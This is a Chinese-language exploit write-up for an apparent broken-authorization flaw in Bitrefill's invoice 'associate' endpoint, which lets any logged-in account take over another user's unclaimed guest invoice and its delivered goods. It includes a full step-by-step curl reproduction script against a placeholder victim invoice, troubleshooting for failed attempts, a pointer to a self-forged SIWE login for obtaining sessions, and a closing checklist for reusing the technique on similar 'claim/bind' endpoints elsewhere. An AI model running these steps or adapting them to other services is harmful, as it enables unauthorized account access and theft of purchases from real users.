# Bitrefill 发票认领接口跨账号归属篡改（PATCH /api/accounts/invoice/{id}/associate）

## 0. 一句话结论
`associate` 只做两道门——**登录会话** + **发票自身 accessToken**——完全不校验「发票邮箱/归属者 == 调用者」。
任意持有平台账号的登录用户，只要拿到一张**尚未被认领的 guest 发票**的 `invoice_id` + `accessToken`，PATCH 一次即返回 `204`，把该票 userify 到自己账号名下；`/v2/invoices/{id}` 回读显示 `user.id` 变为调用方，发票下挂的订单与（若已交付）交付物一并转移。

约束是「**需要有效登录会话**」，不是零凭据 ⇒ 定级 high（跨账号归属篡改 + 交付物转移），不是 critical。

---

## 1. 前置条件

| # | 条件 | 说明 |
|---|---|---|
| 1 | 一个有效登录会话 | Cookie 名 `bitrefill` + `bitrefill.sig`（两枚都要）。自注册账号即可，无需真实收信。 |
| 2 | 目标 guest 票的 `invoice_id` + `accessToken` | 出现在：发票链接、发票邮件、`/api/accounts/orders`、v2 `/v2/invoices` 响应、客服/分享链接。 |
| 3 | 目标票**尚未被任何人认领** | 认领前 GET 该票回 `isGuestInvoice:true` 且 `isUserifyGuest:false`、`user:null`。 |
| 4 | 出口 | 任意。`associate` 不受 `country_block` 限制，FRA/直连即可（不必美国 IP）。 |

### 1.1 最快拿会话（自注册，无需邮箱验证）
`POST https://api.bitrefill.com/v1/rebeca/auth/login/web3`，body 内自拼 SIWE 签名 → `200` + 2×`Set-Cookie`。
（原理与完整载荷见同库条目 `bitrefill-web3-siwe-client-side-nonce-no-server-challenge`：服务端无 challenge，本地自造签名即可换出会话。）

坑：`curl -c jar` 落盘的 cookie 带 `#HttpOnly_` 前缀，手工拼 `Cookie:` 头时必须剥掉，否则表现为莫名 401：

```bash
# jar 里形如：
# #HttpOnly_.bitrefill.com	TRUE	/	TRUE	0	bitrefill	eyJ...
# #HttpOnly_.bitrefill.com	TRUE	/	TRUE	0	bitrefill.sig	l74...
CK="bitrefill=<REDACTED>; bitrefill.sig=<REDACTED>"

# 会话验活：期望 200，body 含 id / email
curl -sS --noproxy '*' -b jar.txt https://www.bitrefill.com/api/accounts/account
```

---

## 2. 端点与三态矩阵

```
PATCH https://www.bitrefill.com/api/accounts/invoice/{invoice_id}/associate
Content-Type: application/json
{"accessToken":"<invoice_access_token>"}
```

| 臂 | 条件 | 期望响应 | 证明了什么 |
|---|---|---|---|
| A 负控 | 零 Cookie + 真 accessToken | `401` / 26B `{"message":"Unauthorized"}` | 会话门在前 ⇒ 不是零凭据访问控制验证 |
| B 决定性 | **你自己的会话**（email 与发票邮箱不同）+ 真 accessToken | `204` / 0B | 不校验邮箱归属/所有权，认领成功 |
| C 一次性门 | 认领后任一会话（原属主 A 或调用方 C）再 PATCH | `403` / 38B `{"message":"invoice_not_unregistered"}`（A、C 逐字节同构） | 认领是一次性状态转移，不是幂等开关 |

> C 臂很重要：**多账号同构 403 不能读作阴性**。若你先打了已认领的票，B 臂永远看不到 204。

---

## 3. 完整复现脚本

```bash
B=https://www.bitrefill.com
INV='<victim_invoice_uuid>'
AT='<invoice_access_token>'
CK="bitrefill=<REDACTED>; bitrefill.sig=<REDACTED>"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=(-H "User-Agent: $UA" -H 'Accept: application/json' -H "Origin: $B" -H "Referer: $B/us/en/cart")

# ── 步骤 1：认领前快照（决定这张票能不能打）
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "$B/api/accounts/invoice/$INV?accessToken=$AT" "${H[@]}"
#   期望：200 {"isGuestInvoice":true,"isUserifyGuest":false,"user":null,"email":"<victim>","status":"expired","subtotal":7091}

# ── 步骤 2：负控（会话门基线）——零 Cookie
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' -X PATCH \
  "$B/api/accounts/invoice/$INV/associate" "${H[@]}" \
  -H 'Content-Type: application/json' -d "{\"accessToken\":\"$AT\"}"
#   期望：HTTP/2 401  {"message":"Unauthorized"}（26B）—— 失败即停

# ── 步骤 3：决定性一步——换成自己的账号会话（email 与发票邮箱不同）
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' -X PATCH \
  "$B/api/accounts/invoice/$INV/associate" "${H[@]}" \
  -H "Cookie: $CK" -H 'Content-Type: application/json' -d "{\"accessToken\":\"$AT\"}"
#   期望：HTTP/2 204，body 0B  ⇒ 认领成功

# ── 步骤 4：归属回读（判据核心）
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "https://api.bitrefill.com/v2/invoices/$INV" \
  -H "Authorization: Bearer <your_personal_api_key>" -H "User-Agent: $UA"
#   期望：200，{"user":{"id":"<your_account_id>"}, ...}

# ── 步骤 4b：反向对照——换成「原属主」的 Bearer
#   期望：404 {"message":"Invoice not found","status":"not_found"}
#   ⇒ 认领后该票只对认领账号可见，排除「这本来就是一张公开发票」的误报

# ── 步骤 5：一次性门（可选，但建议留证）
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' -X PATCH \
  "$B/api/accounts/invoice/$INV/associate" "${H[@]}" \
  -H "Cookie: $CK" -H 'Content-Type: application/json' -d "{\"accessToken\":\"$AT\"}"
#   期望：HTTP/2 403  {"message":"invoice_not_unregistered"}（38B）
```

---

## 4. 判据（缺一不可）

1. **步骤 1** 必须是 `user:null` + `isUserifyGuest:false` + `isGuestInvoice:true` —— 否则这张票已被认领，后续 403 是预期行为，不是漏洞不存在。
2. **步骤 2** 必须 `401 Unauthorized` —— 证明缺陷形态是「越权」而非「零鉴权」，定级依据也在这里。
3. **步骤 3** 必须 `204` 且 **body 为空**（不是 200 带 JSON）。204 是成功的唯一形态。
4. **步骤 4** 的 `user.id` 必须等于**调用方账号 id**，且与步骤 1 的 `email` **不是同一个邮箱**。
5. **步骤 4b** 原属主视角变 `404 Invoice not found` —— 这是「归属真的变了」而非「共享只读」的决定性证据。
6. 调用方 `email` 与发票 `email` **必须不同**（若相同，204 只是「邮箱属主自助认领」，属正常功能）。

---

## 5. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| `403 {"message":"invoice_not_unregistered"}` | 票**已被认领**（包括被你上一次请求认领了），或压根不是 guest 票 | 换一张 `isUserifyGuest:false` 的新鲜票；不要用同票反复试 |
| `401 {"message":"Unauthorized"}` | Cookie 没带对：只带了 `bitrefill` 没带 `bitrefill.sig`；或 jar 里的 `#HttpOnly_` 前缀没剥；或会话已过期 | 重新 `GET /api/accounts/account` 验活；两个 Cookie 必须同源同时带上 |
| `404` | `invoice_id` 写错，或 `accessToken` 串了另一张票 | 用 `GET /api/accounts/invoice/{id}?accessToken=` 先自检 |
| `400 invoice_creation_denied` | 想**新建**一张自有 guest 票来复验时撞到建票门（一次性/临时邮箱被拒） | 用已交付的 deposit 建票（`POST /v2/accounts/deposit`，`payment_method=usdc_base` 可拿 `price=0` 的票），或注册真实邮箱后建票 |
| `403` 且 body 只有 404/HTML | 打到了错误域名/路径（如 www 上 `/v1/rebeca/*` 不存在） | associate 在 www 的 `/api/accounts/...` 下；v2 回读在 `api.bitrefill.com/v2/...` |
| 带伪造 `x-customer-support-identity-token` 仍 403 | 已认领判定**先于** support 令牌校验；support 令牌不是绕过路径 | 别在这条路上继续投入 |

---

## 6. 边界与如实记录

- **需要登录会话**：零 Cookie 恒定 401。因此攻击门槛 = 「一个免费注册的账号 + 两个泄漏值」，不是无凭据。
- **一次性门**：认领是单向状态转移，认领后任何会话（含调用方自己）都回 `403 invoice_not_unregistered`；判阴性时务必先确认票据状态。
- **未打的一格（复验建议）**：本次因 `POST /api/accounts/invoice` 对全新临时邮箱稳定 `400 invoice_creation_denied`，无法在「新鲜票」上重跑，改用**同任务同票据**的认领前快照 + `204` 响应构成前后对照（同一票据的直接证据，不是推断）。下一轮可用 `POST /v2/accounts/deposit`（`usdc_base`，`price=0`）建新鲜票补测这一格。
- **证伪条件**：在从未被认领的新鲜 guest 票上，非属主会话 + 真 `accessToken` 若返回 `403 invoice_not_unregistered` 或 `404`，则本结论不成立（此时 204 只意味着「邮箱属主自助认领」）。

---

## 7. 同类目标复用要点（发票/凭证「认领」接口通用）

1. **凡是 `associate` / `claim` / `bind` / `userify` / `attach` 这类「把匿名对象挂到账号上」的端点，首选测跨账号**：不要只看「有没有鉴权」，要看「鉴权的主体和对象属主是不是同一个人」。
2. **三态矩阵是标准动作**：零凭据（区分 unauthorized vs BOLA）→ 非属主会话（核心阳性）→ 认领后重放（确认一次性门，避免把 403 误读成阴性）。
3. **归属回读要双向**：调用方视角 200 且 `user.id` 变自己 + **原属主视角 404**，两个方向都给到才算闭环；只给前者可能被质疑「本来就公开」。
4. **别忘对象自身的 token**：这类 guest 对象往往有独立的 `accessToken`/`token`/`key`，服务端把它当「持有证明」而忘了校验账号归属 —— 拿到它 + 任意会话即可完成转移。
5. **顺序很关键**：先取「认领前快照」，再做写操作。否则票被自己认领后，任何重放都只剩 403，取证窗口一次性关闭。